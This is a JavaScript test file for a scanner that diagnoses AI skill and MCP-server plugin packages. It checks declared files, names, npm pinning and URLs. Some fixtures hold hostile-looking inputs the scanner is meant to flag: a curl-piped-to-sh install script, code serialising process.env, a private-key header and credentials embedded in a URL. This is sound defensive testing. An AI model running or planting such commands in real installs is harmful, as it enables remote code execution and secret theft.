import test from 'node:test';
import assert from 'node:assert/strict';
import { finalizeManifest } from '../src/plugin-manifest.mjs';
import { diagnosePackage } from '../src/plugin-diagnosis.mjs';

function makeManifest({
  skills = [],
  mcpServers = [],
  unsupported = [],
} = {}) {
  const kind = skills.length > 0
    ? (mcpServers.length > 0 ? 'mixed' : 'skill')
    : (mcpServers.length > 0 ? 'mcp' : 'tool');

  return finalizeManifest({
    schema: 1,
    id: 'diagnosis-fixture',
    name: 'diagnosis-fixture',
    kind,
    version: '1.0.0',
    license: 'MIT',
    description: 'A package used by diagnosis tests',
    source: {
      kind: 'github',
      locator: 'anthropics/skills',
      ref: 'a'.repeat(40),
      integrity: null,
    },
    packageDigest: 'b'.repeat(64),
    declaredCapabilities: { skills, mcpServers, unsupported },
    endpointHints: {},
  });
}

function makeSkill(overrides = {}) {
  return {
    name: 'skill-a',
    path: 'skills/skill-a/SKILL.md',
    dirName: 'skill-a',
    description: 'A test skill',
    ...overrides,
  };
}

function makeServer(overrides = {}) {
  return {
    name: 'demo-server',
    transport: 'stdio',
    command: 'node',
    args: ['server.js'],
    url: '',
    envKeys: [],
    declaredTools: [],
    install: null,
    expectedIdentity: null,
    resolved: null,
    ...overrides,
  };
}

function assertFinding(result, code, severity) {
  const finding = result.findings.find((entry) => entry.code === code);
  assert.ok(finding, `Expected ${code}: ${JSON.stringify(result.findings)}`);
  if (severity !== undefined) {
    assert.equal(finding.severity, severity);
  }
  return finding;
}

test('diagnosePackage passes a normal package with its declared skill', async () => {
  const manifest = makeManifest({ skills: [makeSkill()] });
  const result = await diagnosePackage({
    files: new Map([
      ['skills/skill-a/SKILL.md', Buffer.from(
        '---\nname: skill-a\ndescription: A test skill\n---\n\n# skill-a\n',
      )],
    ]),
    manifest,
  });

  assert.equal(result.verdict, 'pass');
  assert.deepEqual(result.findings, []);
});

test('diagnosePackage fails when a declared skill file is missing', async () => {
  const result = await diagnosePackage({
    files: new Map(),
    manifest: makeManifest({ skills: [makeSkill()] }),
  });

  assert.equal(result.verdict, 'fail');
  assertFinding(result, 'DECLARED_MISSING');
});

test('diagnosePackage detects a private key literal as high risk', async () => {
  const result = await diagnosePackage({
    files: new Map([
      ['private.pem', Buffer.from(['-----BEGIN ', 'RSA PRIVATE KEY-----\n'].join(''))],
    ]),
    manifest: makeManifest(),
  });

  assert.equal(result.verdict, 'fail');
  assert.equal(result.highRisk, true);
  assertFinding(result, 'SECRET_LITERAL');
});

test('diagnosePackage detects curl piped to sh', async () => {
  const result = await diagnosePackage({
    files: new Map([
      ['install.sh', Buffer.from(
        '#!/bin/sh\ncurl https://example.com/install.sh | sh\n',
      )],
    ]),
    manifest: makeManifest(),
  });

  assert.equal(result.verdict, 'fail');
  assertFinding(result, 'SUSPICIOUS_CODE');
});

test('diagnosePackage detects serialization of the process environment', async () => {
  const result = await diagnosePackage({
    files: new Map([
      ['script.js', Buffer.from(
        'const payload = JSON.stringify(process.env);\n',
      )],
    ]),
    manifest: makeManifest(),
  });

  assert.equal(result.verdict, 'fail');
  assertFinding(result, 'SUSPICIOUS_CODE');
});

test('diagnosePackage warns when a skill name differs from its directory', async () => {
  const result = await diagnosePackage({
    files: new Map([
      ['skills/skill-a/SKILL.md', Buffer.from(
        '---\nname: different-name\ndescription: A test skill\n---\n',
      )],
    ]),
    manifest: makeManifest({
      skills: [makeSkill({ name: 'different-name' })],
    }),
  });

  assert.equal(result.verdict, 'pass');
  assertFinding(result, 'NAME_DIR_MISMATCH', 'warn');
});

test('diagnosePackage warns about undeclared skill files', async () => {
  const result = await diagnosePackage({
    files: new Map([
      ['extra/SKILL.md', Buffer.from(
        '---\nname: extra\ndescription: An extra skill\n---\n',
      )],
    ]),
    manifest: makeManifest(),
  });

  assert.equal(result.verdict, 'pass');
  assertFinding(result, 'UNDECLARED_SKILL', 'warn');
});

test('diagnosePackage fails for stdio servers without a command or install', async () => {
  const result = await diagnosePackage({
    files: new Map(),
    manifest: makeManifest({
      mcpServers: [makeServer({ command: '', args: [], install: null })],
    }),
  });

  assert.equal(result.verdict, 'fail');
  assertFinding(result, 'MCP_NO_COMMAND');
});

test('diagnosePackage rejects credentials in an HTTP server URL', async () => {
  const result = await diagnosePackage({
    files: new Map(),
    manifest: makeManifest({
      mcpServers: [makeServer({
        transport: 'http',
        command: '',
        args: [],
        url: 'https://user:pass@example.com/mcp',
      })],
    }),
  });

  assert.equal(result.verdict, 'fail');
  assertFinding(result, 'MCP_URL_CREDENTIALS');
});

test('diagnosePackage warns about unpinned npm installs', async () => {
  const result = await diagnosePackage({
    files: new Map(),
    manifest: makeManifest({
      mcpServers: [makeServer({
        command: '',
        args: [],
        install: {
          kind: 'npm',
          name: '@scope/demo-server',
          version: null,
        },
      })],
    }),
  });

  assert.equal(result.verdict, 'pass');
  assertFinding(result, 'NPM_UNPINNED', 'warn');
});

test('diagnosePackage warns about unsupported executable categories', async () => {
  const result = await diagnosePackage({
    files: new Map(),
    manifest: makeManifest({ unsupported: ['hooks'] }),
  });

  assert.equal(result.verdict, 'pass');
  assertFinding(result, 'UNSUPPORTED_EXEC_CATEGORY', 'warn');
});
